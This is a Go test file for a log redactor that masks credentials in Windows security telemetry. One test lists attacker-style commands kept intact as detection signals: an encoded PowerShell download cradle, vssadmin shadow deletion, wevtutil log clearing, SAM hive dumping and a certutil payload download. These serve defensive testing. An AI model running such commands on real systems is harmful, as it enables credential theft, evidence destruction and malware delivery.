package main

import (
	"encoding/json"
	"strings"
	"testing"
)

func TestRedactSecrets(t *testing.T) {
	cases := []struct {
		in, want string
	}{
		{`net user bob Hunter2! /add`, `net user bob [REDACTED] /add`},
		{`net.exe use \\fs01\c$ /user:CORP\bob S3cret`, `net.exe use \\fs01\c$ /user:CORP\bob [REDACTED]`},
		{`psexec.exe \\h -u admin -p P@ss cmd`, `psexec.exe \\h -u admin -p [REDACTED] cmd`},
		{`tool.exe --password=abc123 --verbose`, `tool.exe --password=[REDACTED] --verbose`},
		{`Connect-Thing -Token eyJxyz -Name a`, `Connect-Thing -Token [REDACTED] -Name a`},
		{`cmdkey /add:srv /user:bob /pass:Pa55`, `cmdkey /add:srv /user:bob /pass:[REDACTED]`},
		{`tool.exe /p:Pa55 /q`, `tool.exe /p:[REDACTED] /q`},
		{`sqlcmd -S db -U sa -P Pa55 -Q x`, `sqlcmd -S db -U sa -P [REDACTED] -Q x`},
		{`wmic /node:h /user:bob /password:Pa55 process list`, `wmic /node:h /user:bob /password:[REDACTED] process list`},
		{`schtasks /create /tn x /ru bob /rp Pa55 /tr c.exe`, `schtasks /create /tn x /ru bob /rp [REDACTED] /tr c.exe`},
		{`curl https://bob:pw@example.com/x`, `curl https://[REDACTED]@example.com/x`},
		{`curl -H "Authorization: Bearer abcdefghijklmnop"`, `curl -H "Authorization: Bearer [REDACTED]"`},
		{`Server=db;User Id=sa;Password=Pa55w0rd;`, `Server=db;User Id=sa;Password=[REDACTED];`},
		{`aws AKIAABCDEFGHIJKLMNOP`, `aws [REDACTED]`},
		{`git clone https://x/?access_token=ghp_abcdefghijklmnopqrstuvwxyz0123456789`, `git clone https://x/?access_token=[REDACTED]`},
		{`ConvertTo-SecureString "Pa55" -AsPlainText`, `ConvertTo-SecureString [REDACTED] -AsPlainText`},
		{`DefaultEndpointsProtocol=https;AccountKey=abc/def==;EndpointSuffix=core`, `DefaultEndpointsProtocol=https;AccountKey=[REDACTED];EndpointSuffix=core`},
	}
	for _, c := range cases {
		r := newRedactor(false, "", "")
		if got := r.String(c.in); got != c.want {
			t.Errorf("String(%q)\n got  %q\n want %q", c.in, got, c.want)
		}
		if len(r.Hits) == 0 {
			t.Errorf("String(%q) recorded no hit", c.in)
		}
	}
}

// What the detection rules look for must survive redaction
func TestRedactKeepsDetectionSignal(t *testing.T) {
	keep := []string{
		`powershell.exe -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA`,
		`vssadmin.exe Delete Shadows /All /Quiet`,
		`rundll32.exe C:\x\a.dll,DllRegisterServer`,
		`wevtutil.exe cl Security`,
		`msbuild.exe /p:Configuration=Release x.csproj`,
		`ping -p 1 host`,
		`reg.exe save HKLM\SAM C:\t\sam.hiv`,
		`certutil.exe -urlcache -split -f http://x/y.exe y.exe`,
		`\??\C:\Windows\System32\cmd.exe`,
		`\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`,
	}
	r := newRedactor(false, "", "")
	for _, s := range keep {
		if got := r.String(s); got != s {
			t.Errorf("String(%q) = %q, want it unchanged", s, got)
		}
	}
}

func TestPseudonymize(t *testing.T) {
	r := newRedactor(true, "LAB-WIN10", "CORP")
	got := r.String(`C:\Users\Alice\AppData\x.exe \\LAB-WIN10\share CORP\alice C:\Users\Public\a \Device\HarddiskVolume3\Users\bob\b`)
	want := `C:\Users\user1\AppData\x.exe \\HOST\share DOMAIN\alice C:\Users\Public\a \Device\HarddiskVolume3\Users\user2\b`
	if got != want {
		t.Errorf("got  %q\nwant %q", got, want)
	}
	// The same user gets the same pseudonym, whatever its case
	if got := r.String(`C:\users\ALICE\y`); got != `C:\users\user1\y` {
		t.Errorf("got %q", got)
	}
	// A computer name inside a longer word is left alone
	if got := r.String(`LAB-WIN10X`); got != `LAB-WIN10X` {
		t.Errorf("got %q", got)
	}
}

func TestRedactLineKeepsOrderAndNumbers(t *testing.T) {
	raw := []byte(`{"Event":"ProcessCreated","PID":4242,"CommandLine":"net user bob pw1 /add","Seq":1764421200000123,"Time":"2026/11/29 14:00:00.123","Big":9007199254740993,"Html":"<a&b>"}`)
	line, _ := parseLogLine(raw)
	r := newRedactor(false, "", "")
	out, err := r.Line(raw, line.Fields)
	if err != nil {
		t.Fatal(err)
	}
	want := `{"Event":"ProcessCreated","PID":4242,"CommandLine":"net user bob [REDACTED] /add","Seq":1764421200000123,"Time":"2026/11/29 14:00:00.123","Big":9007199254740993,"Html":"<a&b>"}`
	if string(out) != want {
		t.Errorf("got  %s\nwant %s", out, want)
	}
	// Nothing to redact: the line is passed through byte for byte
	clean := []byte(`{"Event":"FileCreated", "PID":1,"Path":"C:\\x"}`)
	cl, _ := parseLogLine(clean)
	if out, _ := r.Line(clean, cl.Fields); string(out) != string(clean) {
		t.Errorf("clean line changed: %s", out)
	}
}

func TestRedactRegistrySecretValue(t *testing.T) {
	raw := []byte(`{"Event":"RegistrySetValue","PID":1,"Key":"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon","ValueName":"DefaultPassword","Type":"REG_SZ","DataSize":10,"Data":"Hunter2","DataHex":"480075006e00"}`)
	line, _ := parseLogLine(raw)
	r := newRedactor(false, "", "")
	out, err := r.Line(raw, line.Fields)
	if err != nil {
		t.Fatal(err)
	}
	var m map[string]any
	if err := json.Unmarshal(out, &m); err != nil {
		t.Fatal(err)
	}
	if m["Data"] != redacted || m["DataHex"] != redacted || m["DataSize"] != 10.0 || m["ValueName"] != "DefaultPassword" {
		t.Errorf("got %s", out)
	}
	if strings.Contains(string(out), "Hunter2") {
		t.Errorf("secret leaked: %s", out)
	}
}
